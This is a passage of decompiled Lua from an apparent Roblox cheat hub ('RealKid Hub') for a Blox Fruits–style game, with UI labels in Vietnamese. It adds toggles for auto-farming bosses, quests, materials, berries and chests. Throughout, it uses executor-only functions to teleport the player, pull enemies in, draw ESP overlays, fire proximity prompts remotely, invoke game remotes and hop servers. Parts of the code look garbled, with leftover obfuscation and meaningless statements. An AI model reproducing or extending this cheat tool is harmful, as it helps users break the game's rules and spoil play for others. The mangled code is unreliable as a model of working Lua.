												if not v59:FindFirstChild("Humanoid") then
													return
												end

												if v59.Humanoid.Health <= 0 then
													return
												end

												if _G.Level then
													v187(v59, _G.Level)
												else
													v6.Kill(v59, _G.Dojo_WhiteBelt_Farm)
												end

												BringEnemy()

												if not _G.Level then
													return
												end

												if not v59.Parent then
													return
												end

												if not v59:FindFirstChild("Humanoid") then
													return
												end

												if v59.Humanoid.Health <= 0 then
													return
												end
											end

											return
										else
											if not v56 then
												return
											end

											local position = typeof(v56) == "CFrame" and v56.Position or v56

											if not ((Vector3.new(
												humanoidRootPart.Position.X,
												0,
												humanoidRootPart.Position.Z
											) - Vector3.new(position.X, 0, position.Z)).Magnitude > 20) then
												return
											end

											_tp(v56)
											return
										end
									end
								elseif v57 then
									local position = typeof(v57) == "CFrame" and v57.Position or v57

									if (Vector3.new(humanoidRootPart.Position.X, 0, humanoidRootPart.Position.Z) - Vector3.new(position.X, 0, position.Z)).Magnitude > 8 then
										local v59 = typeof(v57) == "CFrame" and v57 * CFrame.new(0, 0, 5)

										if v59 then
											_tp(v59)
											return
										else
											local v60 = CFrame.new(v57) * CFrame.new(0, 0, 5)
											_tp(v60)
											return
										end
									else
										task.wait(0.5)
										commF_:InvokeServer("StartQuest", v55, v54)
										task.wait(1)
										return
									end
								else
									if not v56 then
										return
									end

									_tp(v56)
									return
								end
							else
								if not _G.AutoFarm_Bone then
									return
								end

								if not World3 then
									return
								end

								if _G.AcceptQuestC and not v47 then
									if (cframe3.Position - humanoidRootPart.Position).Magnitude > 8 then
										_tp(cframe3)
										return
									else
										task.wait(0.5)
										local unpack = unpack
										commF_:InvokeServer(unpack(v46[math.random(1, 4)]))
										task.wait(0.5)
										return
									end
								else
									local v52 = GetConnectionEnemies(v42, true)

									if not v52 then
										_tp(CFrame.new(-9505.8720703125, 172.10482788085938, 6158.9931640625))
										return
									end

									local humanoidRootPart2 = v52:FindFirstChild("HumanoidRootPart")
									local position = humanoidRootPart2 and humanoidRootPart2.Position

									if position then
										while true do
											task.wait()

											if v52.Parent ~= enemies then
												break
											end

											local humanoidRootPart3 = v52:FindFirstChild("HumanoidRootPart")

											if not humanoidRootPart3 then
												return
											end

											if (humanoidRootPart3.Position - position).Magnitude > 90 then
												local dutditattach = humanoidRootPart3:FindFirstChild("dutditattach")

												if not dutditattach then
													return
												end

												dutditattach:Destroy()
												return
											end

											v187(v52, _G.AutoFarm_Bone, position)
											BringEnemy(position, set)

											if not _G.AutoFarm_Bone then
												return
											end

											if v52.Parent ~= enemies then
												return
											end

											if not v52:FindFirstChild("HumanoidRootPart") then
												return
											end

											if not v52:FindFirstChild("Humanoid") then
												return
											end

											if v52.Humanoid.Health <= 0 then
												return
											end
										end
									end

									return
								end
							end

							commF_:InvokeServer("AbandonQuest")
							task.wait(0.5)
						end
					end
				end)
			end
		end)

		if World3 then
			local v191 = Players:AddParagraph("Tyrant of the Skies", "Đang kiểm tra...")
			task.spawn(function()
				pcall(function()
					while task.wait(1) do
						local Workspace = game:GetService("Workspace")

						if Workspace.Enemies:FindFirstChild("Tyrant of the Skies") then
							v191:SetDesc("Đã Spawn!")
						else
							v191:SetDesc("Không có")
						end
					end
				end)
			end)

			local function v192()
				pcall(function()
					local islandModel = workspace.Map.TikiOutpost.IslandModel
					local v43 = {
						islandModel,
						islandModel,
						islandModel.IslandChunks.E,
						islandModel.IslandChunks.E,
					}

					for i, v44 in ipairs(v43) do
						local child = v44:FindFirstChild("Eye" .. i)

						if child then
							local _transparency = child.Transparency
						end
					end
				end)
			end

			local v193 = Players:AddParagraph("Eyes Tyrant Status", "Đang kiểm tra...")
			task.spawn(function()
				while task.wait(1) do
					v192()
					v193:SetDesc("Trạng thái: " .. 0 .. "/4 mắt")
				end
			end)
			Players:AddToggle({
				FarmFlags = { "FarmTyrant" },
				Name = "Farm Tyrant + Monster",
				Description = "Farm Quái Và Đánh Boss",
				Default = false,
				Flag = "auto_farm_tyrant",
				Callback = function(farmTyrant)
					_G.FarmTyrant = farmTyrant
				end,
			})
			Players:AddToggle({
				FarmFlags = { "FarmPhaBinh" },
				Name = "Break the Bottle and Summon Boss",
				Description = "Phá Bình Triệu Hồi Boss",
				Default = false,
				Flag = "auto_break_bottle",
				Callback = function(farmPhaBinh)
					_G.FarmPhaBinh = farmPhaBinh

					if not farmPhaBinh then
						local getgenv = getgenv()
						getgenv.TyrantBottleTarget = nil

						if not StopTween then
							return
						end

						pcall(StopTween)
					end
				end,
			})
			Players:AddToggle({
				Name = "Use Skull Guitar for Bottles",
				Description = "Dùng Skull Guitar thay vì spam chiêu khi phá bình",
				Default = false,
				Flag = "tyrant_skull_guitar",
				Callback = function(useSkullGuitarBottles)
					_G.UseSkullGuitarBottles = useSkullGuitarBottles

					if not useSkullGuitarBottles then
						local getgenv = getgenv()
						getgenv.TyrantBottleTarget = nil
					end
				end,
			})
			_G.IsBreakingBottles = false
			task.spawn(function()
				while task.wait(Sec) do
					workspace.Enemies:FindFirstChild("Tyrant of the Skies")

					if _G.FarmPhaBinh then
						v192()
					end

					_G.IsBreakingBottles = false
					local getgenv = getgenv()
					getgenv.TyrantBottleTarget = nil
				end
			end)
		end

		Players:AddToggle({
			Name = "Accept Quests",
			Description = "Chấp nhận nhiệm vụ Bone/Cake/Tyrant",
			Default = false,
			Flag = "accept_quests",
			Callback = function(acceptQuestC)
				_G.AcceptQuestC = acceptQuestC
			end,
		})
		Players:AddSection("Boss Farm")
		Players:AddDropdown({
			Name = "Choose Boss",
			Description = "Lựa chọn Boss muốn Farm",
			Options = Boss,
			Default = "",
			Flag = "Select_Boss_Farm",
			Callback = function(findBoss)
				_G.FindBoss = findBoss
			end,
		})
		local v194 = Players:AddParagraph("Boss Status", "Chưa chọn Boss")
		Players:AddToggle({
			Name = "Auto Accept Quest",
			Description = "Tự động nhận nhiệm vụ từ NPC trước khi đánh",
			Default = false,
			Flag = "AutoQuestBoss",
			Callback = function(autoQuestBoss)
				_G.AutoQuestBoss = autoQuestBoss
			end,
		})

		local function v195(p, p2)
			if p and not p2 then
				if _G.AutoFarmGeneral then
					return
				end

				if _G.FarmTyrant then
					return
				end

				if not _G.AutoFarmNear then
					v32:Notify({
						Title = "Farm Mastery",
						Desc = "Bật Auto Farm ở trên trước",
						Duration = 4,
					})
				end
			end
		end

		Players:AddToggle({
			FarmFlags = { "AutoBoss" },
			Name = "Auto Farm Boss",
			Description = "Tự động dịch chuyển và tiêu diệt Boss",
			Default = false,
			Flag = "AutoBossToggle",
			Callback = function(autoBoss)
				_G.AutoBoss = autoBoss
			end,
		})
		Players:AddToggle({
			Name = "Hop After Boss",
			Description = "Tự đổi server sau khi đánh chết boss đã chọn. Cần bật Auto Farm Boss.",
			Default = false,
			Flag = "HopAfterBoss",
			Callback = function(hopAfterBoss)
				_G.HopAfterBoss = hopAfterBoss
			end,
		})
		task.spawn(function()
			while task.wait(1) do
				pcall(function()
					if not _G.FindBoss then
						v194:SetDesc("Chưa chọn Boss")
						return
					end

					if _G.FindBoss == "" then
						v194:SetDesc("Chưa chọn Boss")
						return
					end

					local v43 = QuestBeta()[1]

					if not v43 then
						return
					end

					if GetConnectionEnemies(v43) then
						v194:SetDesc("🟢 Đang Sống: " .. v43)
					else
						v194:SetDesc("🔴 Đã Chết: " .. v43 .. " (Đang chờ hồi sinh...)")
					end
				end)
			end
		end)
		task.spawn(function()
			while task.wait(Sec) do
				if _G.AutoBoss then
					pcall(function()
						local character = plr.Character

						if not character then
							return
						end

						if not character:FindFirstChild("Humanoid") then
							return
						end

						if character.Humanoid.Health <= 0 then
							return
						end

						if not _G.FindBoss then
							return
						end

						if _G.FindBoss == "" then
							return
						end

						local findBoss = _G.FindBoss
						local v43 = QuestBeta()
						local v44 = v43[1]
						local v45 = v43[2]
						local v46 = v43[3]
						local v47 = v43[4]
						local v48 = v43[5]
						local v49 = GetConnectionEnemies(v44, true)
						local v50 = v12() and v13(v44, v46, 1)

						if _G.AutoQuestBoss and v46 and v45 and v48 and not v50 then
							if plr:DistanceFromCharacter(v48.Position) > 20 then
								_tp(v48)
							else
								task.wait(0.2)

								if v12() then
									replicated.Remotes.CommF_:InvokeServer("AbandonQuest")
								end

								replicated.Remotes.CommF_:InvokeServer("StartQuest", v46, v45)
								task.wait(0.5)
							end
						else
							local humanoid = v49 and v49:FindFirstChildOfClass("Humanoid")

							if humanoid and humanoid.Health > 0 then
								repeat
									v6.Kill(v49, _G.AutoBoss)
									task.wait(Sec)
								until
									not (_G.HopAfterBoss and _G.AutoBoss)
									or _G.FindBoss ~= findBoss
									or plr.Character ~= character
									or character.Humanoid.Health <= 0
									or not v49.Parent
									or humanoid.Health <= 0

								if not _G.HopAfterBoss then
									return
								end

								if not _G.AutoBoss then
									return
								end

								if _G.FindBoss ~= findBoss then
									return
								end

								if not (humanoid.Health <= 0) then
									return
								end

								if not GetConnectionEnemies(v44) then
									Hop()
								end
							else
								if not v47 then
									return
								end

								if not (plr:DistanceFromCharacter(v47.Position) > 50) then
									return
								end

								_tp(v47)
							end
						end
					end)
				end
			end
		end)
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.TravelDres then
						return
					end

					if not World1 then
						return
					end

					if not (plr.Data.Level.Value >= 700) then
						return
					end

					local v43 = replicated.Remotes.CommF_:InvokeServer("DressrosaQuestProgress")

					if v43.UsedKey == false then
						replicated.Remotes.CommF_:InvokeServer("DressrosaQuestProgress", "Detective")
						EquipWeapon("Key")
						local cframe = CFrame.new(1288.73, 35.9, -1361.06)

						repeat
							task.wait()
							_tp(cframe)
							local v44 = v15()
							local travelDres = _G.TravelDres
							local v45

							if travelDres then
								v45 = v44 and (v44.Position - cframe.Position).Magnitude <= 5
							else
								v45 = not travelDres
							end
						until v45
					elseif v43.KilledIceBoss == false then
						local v44 = GetConnectionEnemies("Ice Admiral")

						if v44 and v6.Alive(v44) then
							repeat
								task.wait()
								v6.Kill(v44, _G.TravelDres)
							until _G.TravelDres == false or v44.Humanoid.Health <= 0

							task.wait(2)
							replicated.Remotes.CommF_:InvokeServer("TravelDressrosa")
						else
							_tp(CFrame.new(1144.5270996094, 7.3292083740234, -1164.7322998047), 1.5)
						end
					else
						if v43.KilledIceBoss ~= true then
							return
						end

						replicated.Remotes.CommF_:InvokeServer("TravelDressrosa")
					end
				end)
			end
		end)
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.AutoZou then
						return
					end

					if not World2 then
						return
					end

					if not (plr.Data.Level.Value >= 1500) then
						return
					end

					local commF_ = replicated.Remotes.CommF_
					local v43 = tonumber(commF_:InvokeServer("BartiloQuestProgress", "Bartilo"))

					if v43 == 0 then
						local v44 = v43 // 1
						bit32.band(v44, 16383)
						v12()
					elseif v43 == 1 then
						GetConnectionEnemies("Jeremy", true)
					elseif v43 == 2 then
						local _newCFrame = CFrame.new
					elseif v43 == 3 then
						commF_:InvokeServer("GetUnlockables")
					end
				end)
			end
		end)
		Players:AddSection("Miscellanea / Quest")
		Players:AddSlider({
			Name = "Farm Around Range",
			Default = 500,
			Min = 50,
			Max = 2000,
			Flag = "auto_farm_nearest_range",
			Callback = function(p)
				_G.AutoFarmNearRange = tonumber(p)
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoFarmNear" },
			Name = "Auto Farm Nearest",
			Description = "Farm Xung Quanh",
			Default = false,
			Flag = "auto_farm_nearest",
			Callback = function(autoFarmNear)
				_G.AutoFarmNear = autoFarmNear
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.AutoFarmNear then
						return
					end

					local humanoidRootPart = plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")

					for _, child in pairs(workspace.Enemies:GetChildren()) do
						if not (humanoidRootPart and child:FindFirstChild("Humanoid") and child:FindFirstChild("HumanoidRootPart") and (child.HumanoidRootPart.Position - humanoidRootPart.Position).Magnitude <= (_G.AutoFarmNearRange or 500)) then
							continue
						end

						if not (child.Humanoid.Health > 0) then
							continue
						end

						repeat
							task.wait()
							v187(child, _G.AutoFarmNear)
							BringEnemy()
							local autoFarmNear = _G.AutoFarmNear
							local v43 = if autoFarmNear then not child.Parent else not autoFarmNear
						until v43 or child.Humanoid.Health <= 0
					end
				end)
			end
		end)

		if World3 then
			Players:AddToggle({
				FarmFlags = { "AutoRaidCastle" },
				Name = "Auto Pirate Raid",
				Description = "Auto Đánh Hải Tặc",
				Default = false,
				Flag = "auto_pirate_raid",
				Callback = function(autoRaidCastle)
					_G.AutoRaidCastle = autoRaidCastle
				end,
			})
		end

		Players:AddDropdown({
			Name = "Choose Material",
			Description = "Chọn Nguyên Liệu",
			Options = MaterialList,
			Flag = "material_choice",
			Callback = function(selectMaterial)
				local getgenv = getgenv()
				getgenv.SelectMaterial = selectMaterial
			end,
		})
		Players:AddToggle({
			FarmFlags = { "AutoMaterial" },
			Name = "Auto Materials",
			Description = "Farm Nguyên Liệu",
			Default = false,
			Flag = "auto_farm_materials",
			Callback = function(autoMaterial)
				_G.AutoMaterial = autoMaterial
			end,
		})
		task.spawn(function()
			local function fn(child, name)
				if not child:FindFirstChild("Humanoid") then
					return
				end

				if not child:FindFirstChild("HumanoidRootPart") then
					return
				end

				if not (child.Humanoid.Health > 0) then
					return
				end

				if child.Name == name then
					while true do
						task.wait()
						v6.Kill(child, _G.AutoMaterial)
						BringEnemy()

						if not _G.AutoMaterial then
							break
						end

						if not child.Parent then
							return
						end

						if child.Humanoid.Health <= 0 then
							return
						end
					end
				end
			end

			local function fn2()
				local pairs = pairs
				local Workspace = game:GetService("Workspace")

				for _, child in pairs(Workspace._WorldOrigin.EnemySpawns:GetChildren()) do
					for _, v43 in ipairs(MMon) do
						if not (string.find(child.Name, v43) and (game.Players.LocalPlayer.Character.HumanoidRootPart.Position - child.Position).Magnitude >= 10) then
							continue
						end

						_tp(child.CFrame * Pos)
					end
				end
			end

			while task.wait(Sec) do
				if _G.AutoMaterial then
					local fn68
					fn68 = fn
					pcall(function()
						if getgenv().SelectMaterial then
							MaterialMon(getgenv().SelectMaterial)
							_tp(MPos)
						end

						for _, v43 in ipairs(MMon) do
							for _, child in pairs(workspace.Enemies:GetChildren()) do
								fn68(child, v43)
							end
						end

						fn2()
					end)
				end
			end
		end)

		if World2 then
			Players:AddToggle({
				FarmFlags = { "AutoEctoplasm" },
				Name = "Auto Farm Ectoplasm",
				Description = "Farm Vật Chất Kì Dị",
				Default = false,
				Flag = "auto_farm_ectoplasm",
				Callback = function(autoEctoplasm)
					_G.AutoEctoplasm = autoEctoplasm
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.AutoEctoplasm then
							return
						end

						local v43 = GetConnectionEnemies({
							"Ship Deckhand",
							"Ship Engineer",
							"Ship Steward",
							"Ship Officer",
						})

						if v6.Alive(v43) then
							while true do
								task.wait()
								v6.Kill(v43, _G.AutoEctoplasm, nil, nil, function(p)
									if not _G.AutoEctoplasm then
										return
									end

									_tp(p)
								end)
								BringEnemy()

								if not _G.AutoEctoplasm then
									break
								end

								if not v43.Parent then
									return
								end

								if v43.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(916.928589, 181.092773, 33422))
						end
					end)
				end
			end)
			callback3:AddSection("Progression Quests")
			callback3:AddToggle({
				FarmFlags = { "Bartilo_Quest" },
				Name = "Auto Complete Bartilo Quest",
				Description = "Auto Hoàn Thành Nhiệm Vụ Bartilo",
				Default = false,
				Flag = "auto_bartilo_quest",
				Callback = function(bartilo_Quest)
					_G.Bartilo_Quest = bartilo_Quest
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.Bartilo_Quest then
							if not _G.Auto_RaceV3 then
								return
							end

							if replicated.Remotes.CommF_:InvokeServer("BartiloQuestProgress", "Bartilo") == 3 then
								return
							end
						end

						if not (Lv >= 850) then
							return
						end

						v13("Swan Pirate", "BartiloQuest", 50)
						local v43 = replicated.Remotes.CommF_:InvokeServer("BartiloQuestProgress", "Bartilo")

						if v43 == 0 then
							local v44 = v43 // 1
							bit32.band(v44, 16383)
							_G.Level = false
						elseif replicated.Remotes.CommF_:InvokeServer("BartiloQuestProgress", "Bartilo") == 1 then
							_G.Level = false
						else
							if replicated.Remotes.CommF_:InvokeServer("BartiloQuestProgress", "Bartilo") ~= 2 then
								return
							end

							repeat
								task.wait()
								_tp(CFrame.new(
									-1830.83972,
									10.5578213,
									1680.60229,
									0.979988456,
									-2.02152783e-8,
									-0.199054286,
									2.20792113e-8,
									1,
									7.1442483e-9,
									0.199054286,
									-1.13962431e-8,
									0.979988456
								))
								local v44 = (CFrame.new(
									-1830.83972,
									10.5578213,
									1680.60229,
									0.979988456,
									-2.02152783e-8,
									-0.199054286,
									2.20792113e-8,
									1,
									7.1442483e-9,
									0.199054286,
									-1.13962431e-8,
									0.979988456
								).Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 1

								if not v44 then
									local bartilo_Quest = _G.Bartilo_Quest or _G.Auto_RaceV3
									v44 = not bartilo_Quest
								end
							until v44

							local _task = task
						end
					end)
				end
			end)
		end

		if World3 then
			callback3:AddToggle({
				FarmFlags = { "CitizenQuest" },
				Name = "Auto Citizen Quest",
				Description = "Auto Nhiệm Vụ Công Dân",
				Default = false,
				Flag = "auto_citizen_quest",
				Callback = function(citizenQuest)
					_G.CitizenQuest = citizenQuest
				end,
			})
			task.spawn(function()
				local v43

				while task.wait(Sec) do
					pcall(function()
						local v44

						if not _G.CitizenQuest then
							return
						end

						if
							Lv >= 1800
							and replicated.Remotes.CommF_:InvokeServer("CitizenQuestProgress").KilledBandits == false
						then
							if v12() and v13("Forest Pirate", "CitizenQuest", 50) then
								local v45 = GetConnectionEnemies("Forest Pirate")

								if v45 then
									while true do
										task.wait()
										v6.Kill(v45, _G.CitizenQuest)
										BringEnemy()

										if _G.CitizenQuest == false then
											break
										end

										if not v45.Parent then
											return
										end

										if v45.Humanoid.Health <= 0 then
											return
										end

										if not v12() then
											return
										end
									end
								else
									_tp(CFrame.new(-13206.452148438, 425.89199829102, -7964.5537109375))
								end
							else
								_tp(CFrame.new(-12443.8671875, 332.40396118164, -7675.4892578125))

								if not ((Vector3.new(-12443.8671875, 332.4039611816406, -7675.4892578125) - plr.Character.HumanoidRootPart.Position).Magnitude <= 30) then
									return
								end

								task.wait(1.5)

								if v12() then
									replicated.Remotes.CommF_:InvokeServer("AbandonQuest")
								end

								replicated.Remotes.CommF_:InvokeServer("StartQuest", "CitizenQuest", 1)
							end
						elseif
							Lv >= 1800
							and replicated.Remotes.CommF_:InvokeServer("CitizenQuestProgress").KilledBoss == false
						then
							local v45 = GetConnectionEnemies("Captain Elephant")

							if v12() and v13("Captain Elephant", nil, 1) then
								if v45 then
									while true do
										task.wait()
										v6.Kill(v45, _G.CitizenQuest)
										BringEnemy()

										if _G.CitizenQuest == false then
											break
										end

										if v45.Humanoid.Health <= 0 then
											return
										end

										if v45.Parent then
											if not v12() then
												return
											end
										else
											v43 = -(v45 ~= v43)

											while v12() do
												task.wait()
												v6.Kill(v44, _G.CitizenQuest)
												BringEnemy()

												if _G.CitizenQuest == false or v44.Humanoid.Health <= 0 then
													break
												end

												if not v44.Parent then
													v43 = -(v44 ~= v43)
													break
												end
											end

											return
										end
									end
								else
									_tp(CFrame.new(-13374.889648438, 421.27752685547, -4211307 / 512))
								end
							else
								_tp(CFrame.new(-12443.8671875, 332.40396118164, -7675.4892578125))

								if not ((CFrame.new(-12443.8671875, 332.40396118164, -7675.4892578125).Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 4) then
									return
								end

								task.wait(1.5)
								replicated.Remotes.CommF_:InvokeServer("CitizenQuestProgress", "Citizen")
							end
						else
							if not (Lv >= 1800) then
								return
							end

							if replicated.Remotes.CommF_:InvokeServer("CitizenQuestProgress", "Citizen") ~= 2 then
								return
							end

							local _tp = _tp
							local _cframe = CFrame
						end
					end)
				end
			end)
		end

		callback3:AddToggle({
			FarmFlags = { "DummyMan" },
			Name = "Auto Training Dummy",
			Description = "Huấn Luyện Hình Nộm",
			Default = false,
			Flag = "auto_training_dummy",
			Callback = function(dummyMan)
				_G.DummyMan = dummyMan
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				if _G.DummyMan then
					pcall(function()
						if not v12() then
							replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer(unpack({
								[1] = "ArenaTrainer",
							}))
							return
						end

						local v43 = GetConnectionEnemies("Training Dummy")

						if v43 then
							while true do
								task.wait()
								v6.Kill(v43, _G.DummyMan)
								BringEnemy()

								if not _G.DummyMan then
									break
								end

								if not v43.Parent then
									return
								end

								if v43.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(3688.005126953125, 12.746943473815918, 170.20953369140625))
						end
					end)
				end
			end
		end)
		Players:AddToggle({
			FarmFlags = { "AutoBerry" },
			Name = "Auto Collect Berry",
			Description = "Thu thập tất cả Berry trên Map",
			Default = false,
			Flag = "Berry",
			Callback = function(autoBerry)
				_G.AutoBerry = autoBerry
			end,
		})
		Players:AddToggle({
			Name = "Auto Hop Find Berry",
			Description = "Đổi Server khi hết Berry",
			Default = false,
			Flag = "HopBerry",
			Callback = function(autoHopBerry)
				_G.AutoHopBerry = autoHopBerry
			end,
		})

		function berriesEsp()
			if BerryEsp then
				local CollectionService = game:GetService("CollectionService")
				local Players2 = game:GetService("Players")
				local localPlayer = Players2.LocalPlayer
				local tagged = CollectionService:GetTagged("BerryBush")

				for _, instance in ipairs(tagged) do
					for k, attribute in pairs(instance:GetAttributes()) do
						if type(attribute) ~= "string" then
							continue
						end

						local success, result = pcall(function()
							return instance.Parent:GetPivot().Position
						end)

						if not (success and result) then
							continue
						end

						local name = "BerryEspPart_" .. k .. "_" .. tostring(instance)
						local adornee = workspace:FindFirstChild(name)

						if not adornee then
							adornee = Instance.new("Part")
							adornee.Name = name
							adornee.Transparency = 1
							adornee.Size = Vector3.new(1, 1, 1)
							adornee.Anchored = true
							adornee.CanCollide = false
							adornee.Parent = workspace
							local nameEsp = Instance.new("BillboardGui", adornee)
							nameEsp.Name = "NameEsp"
							nameEsp.ExtentsOffset = Vector3.new(0, 1, 0)
							nameEsp.Size = UDim2.new(0, 200, 0, 30)
							nameEsp.Adornee = adornee
							nameEsp.AlwaysOnTop = true
							local textLabel = Instance.new("TextLabel", nameEsp)
							textLabel.Font = Enum.Font.Code
							textLabel.TextSize = 14
							textLabel.TextWrapped = true
							textLabel.Size = UDim2.new(1, 0, 1, 0)
							textLabel.TextYAlignment = Enum.TextYAlignment.Top
							textLabel.BackgroundTransparency = 1
							textLabel.TextStrokeTransparency = 0.5
							textLabel.TextColor3 = Color3.new(
								0.3137255012989044,
								0.9607843160629272,
								0.9607843160629272
							)
							textLabel.Parent = nameEsp
						end

						adornee.CFrame = CFrame.new(result)
						local nameEsp = adornee:FindFirstChild("NameEsp")

						if not (nameEsp and localPlayer.Character) then
							continue
						end

						local v46 = (localPlayer.Character.Head.Position - result).Magnitude / 3
						nameEsp.TextLabel.Text = "[" .. attribute .. "] " .. math.round(v46) .. " M"

						if _G.AutoBerry and math.round(v46) <= 50 then
							adornee:Destroy()
						end
					end
				end
			else
				for _, part in ipairs(workspace:GetChildren()) do
					if part:IsA("Part") and part.Name:match("BerryEspPart_.*") then
						part:Destroy()
					end
				end
			end
		end

		task.spawn(function()
			while task.wait(Sec or 0.1) do
				if _G.AutoBerry then
					pcall(function()
						local CollectionService = game:GetService("CollectionService")
						local v43 = v15()

						if v43 then
							local tagged = CollectionService:GetTagged("BerryBush")

							local function fn(set)
								v43 = v15()

								if not v43 then
									return nil, nil
								end

								local v44 = 1e999
								local v45
								local v46

								for _, instance in ipairs(tagged) do
									if set[instance] then
										continue
									end

									for _, attribute in pairs(instance:GetAttributes()) do
										if type(attribute) == "string" then
											local success, result = pcall(function()
												return instance.Parent:GetPivot()
											end)

											if success and result then
												local magnitude = (v43.Position - result.Position).Magnitude

												if magnitude < v44 then
													v46 = result
													v45 = instance
													v44 = magnitude
												end
											end

											break
										end
									end
								end

								return v45, v46
							end

							local set = {}
							local count = 0
							local count2 = 0

							while _G.AutoBerry and count < 300 do
								count += 1
								local v44, v45 = fn(set)

								if not v44 then
									break
								end

								local v46 = 483599427
								local total = 0

								repeat
									_tp(v45)
									task.wait(Sec)
									v43 = v15()
									total += 0.1
									local autoBerry = _G.AutoBerry
									local v47

									if autoBerry then
										v47 = v43 and (v43.Position - v45.Position).Magnitude <= 10
									else
										v47 = not autoBerry
									end
								until v47 or total > 10

								if not _G.AutoBerry then
									break
								end

								v43 = v15()

								if not v43 or (v43.Position - v45.Position).Magnitude > 10 then
									continue
								end

								set[v44] = true
								task.wait(1)
								local v47, v48, v49 = ipairs(v44:GetChildren())
								local v50

								if type(v47) == "function" then
									v50 = v47
									v47 = v48
								else
									local metatable = getmetatable(v47)
									local v51 = type(metatable) == "table" and rawget(metatable, "__iter")

									if v51 then
										v50, v47, v49 = v51(v47)
									else
										v50 = next
										v49 = nil
									end
								end

								while true do
									local v51
									v49, v51 = v50(v47, v49)

									if v49 == nil or not _G.AutoBerry then
										break
									end

									local proximityPrompt = v51:FindFirstChild("ProximityPrompt")

									if not proximityPrompt then
										continue
									end

									local pcall = pcall
									local v52 = 74175590
									local v53 = v51

									local function fn2()
										local v54 = v53

										if v52 + 180753227 ~= 381759071 then
											return v54.WorldPivot
										end

										local v55 = v52
										v52 = bit32.bxor(v55, 695389959)
										return v54.WorldPivot
									end

									local v54 = (bit32.bxor)(v46, 79878353)
									v52 = bit32.bxor(74175590, v54)
									local success, err = pcall(fn2)

									if not (success and err) then
										continue
									end

									local total2 = 0

									repeat
										_tp(err)
										task.wait(Sec)
										v43 = v15()
										total2 += 0.1
										local autoBerry = _G.AutoBerry
										local v55

										if autoBerry then
											if v43 then
												v55 = (v43.Position - err.Position).Magnitude <= 2
											else
												v55 = v43
											end
										else
											v55 = not autoBerry
										end
									until v55 or total2 > 5

									if not _G.AutoBerry then
										break
									end

									v43 = v15()

									if not v43 or (v43.Position - err.Position).Magnitude > 2 then
										continue
									end

									task.wait(0.3)
									fireproximityprompt(proximityPrompt, 1e999)
									task.wait(0.3)
									count2 += 1
								end
							end

							if count2 ~= 0 then
								return
							end

							if not _G.AutoHopBerry then
								return
							end

							if not _G.AutoBerry then
								return
							end

							v32:Notify({
								Title = "RealKid Hub",
								Content = "Đang hop server tìm berry",
								Image = "rbxassetid://96220014754961",
								Duration = 5,
							})
							task.wait(5)
							Hop()
						end
					end)
				end
			end
		end)
		Players:AddToggle({
			FarmFlags = { "AutoFarmChest" },
			Name = "Auto Collect Chest",
			Description = "Nhặt Rương trong map",
			Default = false,
			Flag = "Chest",
			Callback = function(autoFarmChest)
				_G.AutoFarmChest = autoFarmChest
			end,
		})
		Players:AddSlider({
			Name = "Chest Limit to Hop",
			Default = 45,
			Flag = "MaxChestHop",
			Min = 1,
			Max = 72,
			Increase = 1,
			Callback = function(maxChestHop)
				local getgenv = getgenv()
				getgenv.MaxChestHop = maxChestHop
			end,
		})
		Players:AddToggle({
			Name = "Auto Hop Server",
			Description = "Bật để tự đổi Server khi nhặt đủ số lượng rương",
			Default = getgenv().AutoHopChest,
			Flag = "AutoHopChest",
			Callback = function(autoHopChest)
				local getgenv = getgenv()
				getgenv.AutoHopChest = autoHopChest
			end,
		})
		task.spawn(function()
			local count = 0
			local v43
			local set = {}
			local v44 = false
			local v45 = 0

			while task.wait(Sec) do
				local v46 = false
				pcall(function()
					local v47 = GetBP("God's Chalice")

					if v47 then
						v46 = v47
						return
					end

					local v48 = GetBP("Sweet Chalice")

					if v48 then
						v46 = v48
					else
						v46 = GetBP("Fist of Darkness")
					end
				end)

				if not _G.AutoFarmChest and getgenv().Flags.Chest and not v46 then
					_G.AutoFarmChest = true
				end

				if not (_G.AutoFarmChest or _G.AutoCyborgChest) or v46 then
					continue
				end

				pcall(function()
					if getgenv().AutoHopChest and count >= getgenv().MaxChestHop then
						if type(Hop) ~= "function" then
							return
						end

						Hop()
						task.wait(10)
					else
						local Players2 = game:GetService("Players")
						local character = Players2.LocalPlayer.Character

						if not character then
							return
						end

						if not character:FindFirstChild("HumanoidRootPart") then
							return
						end

						local humanoid = character:FindFirstChildOfClass("Humanoid")

						if humanoid and humanoid.Sit then
							humanoid.Sit = false
						end

						if
							v43
							and (not v43.Parent or v43:GetAttribute("IsDisabled") or set[v43] or SelectedIsland and not v43:IsDescendantOf(SelectedIsland))
						then
							if v44 and (not v43.Parent or v43:GetAttribute("IsDisabled")) then
								count += 1
							end

							v43 = nil
							v44 = false
						end

						local position = character:GetPivot().Position
						local v47 = v43

						if not v47 then
							local ipairs = ipairs
							local CollectionService = game:GetService("CollectionService")
							local v48 = 1e999

							for _, v49 in ipairs(CollectionService:GetTagged("_ChestTagged")) do
								if not v49 or not v49.Parent or (v49:GetAttribute("IsDisabled") or set[v49]) then
									continue
								end

								local selectedIsland = SelectedIsland
								local v50

								if selectedIsland then
									v50 = v49:IsDescendantOf(SelectedIsland)
								else
									v50 = not selectedIsland
								end

								if not v50 then
									continue
								end

								local magnitude = (v49:GetPivot().Position - position).Magnitude

								if not (magnitude < v48) then
									continue
								end

								v48 = magnitude
								v47 = v49
							end
						end

						if not v47 then
							return
						end

						if v47 ~= v43 then
							local now = tick()
							v43 = v47
							v45 = now
							v44 = false
						end

						_tp(v47:GetPivot())

						if (character:GetPivot().Position - v47:GetPivot().Position).Magnitude < 15 then
							v44 = true

							if tick() - v45 > 5 then
								set[v47] = true
								v43 = nil
								v44 = false
							else
								vim1:SendKeyEvent(true, Enum.KeyCode.Space, false, game)
								task.wait(0.05)
								vim1:SendKeyEvent(false, Enum.KeyCode.Space, false, game)
